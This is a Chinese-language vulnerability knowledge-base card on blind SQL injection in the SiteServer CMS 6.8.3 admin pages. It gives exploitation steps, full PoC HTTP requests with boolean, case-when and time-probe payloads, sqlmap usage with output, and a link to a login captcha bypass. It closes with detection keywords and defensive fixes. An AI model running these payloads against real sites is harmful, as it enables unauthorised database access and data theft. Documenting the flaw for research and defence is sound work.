---
id: web-generic-sqli-siteserver-admin-multi-point-blind
title: SiteServer CMS 6.8.3 后台多处 SQL 盲注：pageLogError.aspx POST 字段、pageAdministrator.aspx lastActivityDate、pageUser.aspx searchType
type: scenario
domain: web
path: web/generic/sqli
technique: siteserver-admin-multi-point-blind-sqli
tags:
- web
- sqli
- siteserver
- aspnet
- blind
- boolean-based
- backend
- cms
cve: []
affected_versions: SiteServer CMS 6.8.3（原文标题标注为最新 6.8.3 版本）
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:19:08+08:00'
  notes: 已对照原文与 sqlmap 截图核对：pageLogError.aspx POST 字段、pageAdministrator.aspx lastActivityDate 与 order、pageUser.aspx searchType 三处端点/参数/payload、布尔盲注 payload、roleName 不可注入、646 个请求、IBM DB2 与 POC_3 MySQL 风格探测的差异均如实标注；POC_1 字段名原文未保留、POC_1/POC_3 无成功截图已注明；未复现。
url: /docs/web/generic/sqli/web-generic-sqli-siteserver-admin-multi-point-blind/
draft: false
kb_aliases:
- SiteServer 后台 SQL 盲注
- SiteServer 多处注入
- SiteServer pageLogError.aspx 注入
- SiteServer lastActivityDate 注入
- SiteServer searchType 注入
- SiteServer order 参数注入
---

## 一句话结论

SiteServer CMS 6.8.3 后台多个设置页面把筛选/排序参数直拼进 SQL 查询：`pageLogError.aspx` 的 POST 表单字段、`pageAdministrator.aspx` 的 `lastActivityDate` 与 `order`、`pageUser.aspx` 的 `searchType`，可做布尔盲注（sqlmap 截图确认 `lastActivityDate` 为注入点，`roleName` 不可注入）。

## 原理

- SiteServer CMS 是 ASP.NET（IIS 7.5，`X-Powered-By: ASP.NET`）站点。后台各设置页用于日志/管理员/用户列表筛选的参数（`lastActivityDate`、`order`、`searchType` 等）被直接拼进 SQL 语句，未做参数化或数值类型转换。
- 盲注依赖页面响应差异做布尔判断：`lastActivityDate=3 AND 5634=5634-- -`（恒真）与恒假条件对比页面内容/长度，即可逐位推断；sqlmap 以 `-r inject.txt` 读取保存的请求包，识别出 GET 参数 `lastActivityDate` 为 boolean-based blind 注入点。
- `order` 参数处的 PoC 是 `order=1,(select case when (3*2*1=6 AND 00043=00043) then 1 else 1*(select table_name from information_schema.tables) end)=1`：`case when` 条件为真时返回 1（正常排序），为假时走 `else 1*(select table_name ...)` 触发错误/异常响应，从而形成布尔-报错 oracle（原文未写回显细节，按 payload 结构判断）。
- 原文未明确数据库类型：sqlmap 截图显示 `back-end DBMS: IBM DB2`，而 POC_3 用的是 MySQL 风格 `if(now()=sysdate(),sleep(0),0)` 探测，实际 DBMS 以现场指纹为准。

## 触发条件

- 拥有后台会话（请求需携带 `SS-ADMIN-TOKEN` / `ASP.NET_SessionId` 等管理员 Cookie；可先经登录验证码绕过卡进入）。
- 后台页面 `/SiteServer/settings/pageLogError.aspx`、`pageAdministrator.aspx`、`pageUser.aspx` 可访问。
- 参数直拼 SQL 且页面存在可观测的布尔差异（原文 sqlmap 截图：646 个 HTTP 请求跑出 `lastActivityDate` 注入点）。

## 利用步骤

1. 登录后台拿到管理员会话（如经验证码绕过卡直接 POST `/api/v1/administrators/actions/login`）。
2. POC_1 `pageLogError.aspx`：在 POST 表单字段中插入 `1'"`（单引号+双引号闭合探测；原文请求体把该字段放在最前，字段名未保留），保存请求观察响应差异。
3. POC_2 `pageAdministrator.aspx`：对 `lastActivityDate` 参数做布尔判断，`lastActivityDate=3 AND 5634=5634-- -`；或向 `order` 参数塞 `1,(select case when (...) then 1 else 1*(select table_name from information_schema.tables) end)=1`。
4. POC_3 `pageUser.aspx`：`searchType=if(now()=sysdate(),sleep(0),0)` 做时间/条件探测。
5. 把上述请求保存为 `inject.txt`，`sqlmap -r inject.txt` 跑盲注（截图显示识别 `lastActivityDate (GET)` 为 boolean-based blind，标题 `AND boolean-based blind - WHERE or HAVING clause`，payload `areaId=0&departmentId=0&keyword=1&lastActivityDate=3 AND 5634=5634-- -`）。
6. 复现提示：先访问 PoC 中的地址把数据包保存下来再丢给 sqlmap。

## PoC

```http
POST /SiteServer/settings/pageLogError.aspx HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: <后台管理员会话 Cookie>
Content-Length: 14041

1'"&DdlCategory=api&DdlPluginId=1&IDCollection=36550&TbDateFrom=01/01/1967&TbDateTo=01/01/1967&TbKeyword=1&__EVENTARGUMENT=1&__EVENTTARGET=1&__LASTFOCUS=1&__VIEWSTATE=<VIEWSTATE>
```

```text
GET /SiteServer/settings/pageAdministrator.aspx?areaId=0&departmentId=0&keyword=1&lastActivityDate=3&order=1%2C(select%20case%20when%20(3*2*1=6%20AND%2000043=00043)%20then%201%20else%201*(select%20table_name%20from%20information_schema.tables)end)=1&pageNum=50&roleName= HTTP/1.1
```

```text
GET /SiteServer/settings/pageUser.aspx?creationDate=0&groupId=-1&keyword=&lastActivityDate=0&loginCount=0&pageNum=0&searchType=if(now()=sysdate()%2Csleep(0)%2C0) HTTP/1.1
```

sqlmap（截图）：

```text
sqlmap -r inject.txt
Parameter: lastActivityDate (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: areaId=0&departmentId=0&keyword=1&lastActivityDate=3 AND 5634=5634-- -
```

说明：POC_1 为 POST 字段注入探测、POC_3 仅给出 payload，原文未附这两处成功截图；`lastActivityDate` 由 sqlmap 截图确认可注入。

## 变体与关联

- 同类 SiteServer 注入卡：[[web-generic-sqli-siteserver-ajaxcmsservice-gettitles-union-admin]]（`ajaxCmsService.aspx?type=GetTitles` 的 `title` UNION 注入拖 `bairong_Administrator`）、[[web-generic-sqli-siteserver-cve-2021-42655-librarytext-udf]]（`libraryText/list` keyword 堆叠注入 UDF）；本卡是其后台设置页参数盲注，端点与参数均不同。
- 关联：进入后台所需会话可由 [[web-generic-auth-siteserver-captcha-check-api-separate-login-bypass]] 的验证码绕过直接取得。
- 变体：同一套表的 ASP.NET 后台，凡列表筛选/排序参数（日期、排序、类型）直拼 SQL 均可套用布尔盲注；`information_schema.tables` 可用于跨库表名枚举。

## 检测与防御

- 检测：后台筛选/排序参数出现 `'`、`"`、`--`、`AND`、`case when`、`sleep(`、`information_schema` 等关键字；同一管理员会话对设置页高频请求伴随 `sqlmap` 特征 UA；响应长度随条件真假规律性变化。
- 防御：所有 SQL 用参数化查询/存储过程并对数值参数强制类型转换（`int.Parse`）；对 `order` 等排序字段用白名单映射列名；后台最小权限、及时更新 SiteServer 版本；部署 WAF 与后台异常请求告警。
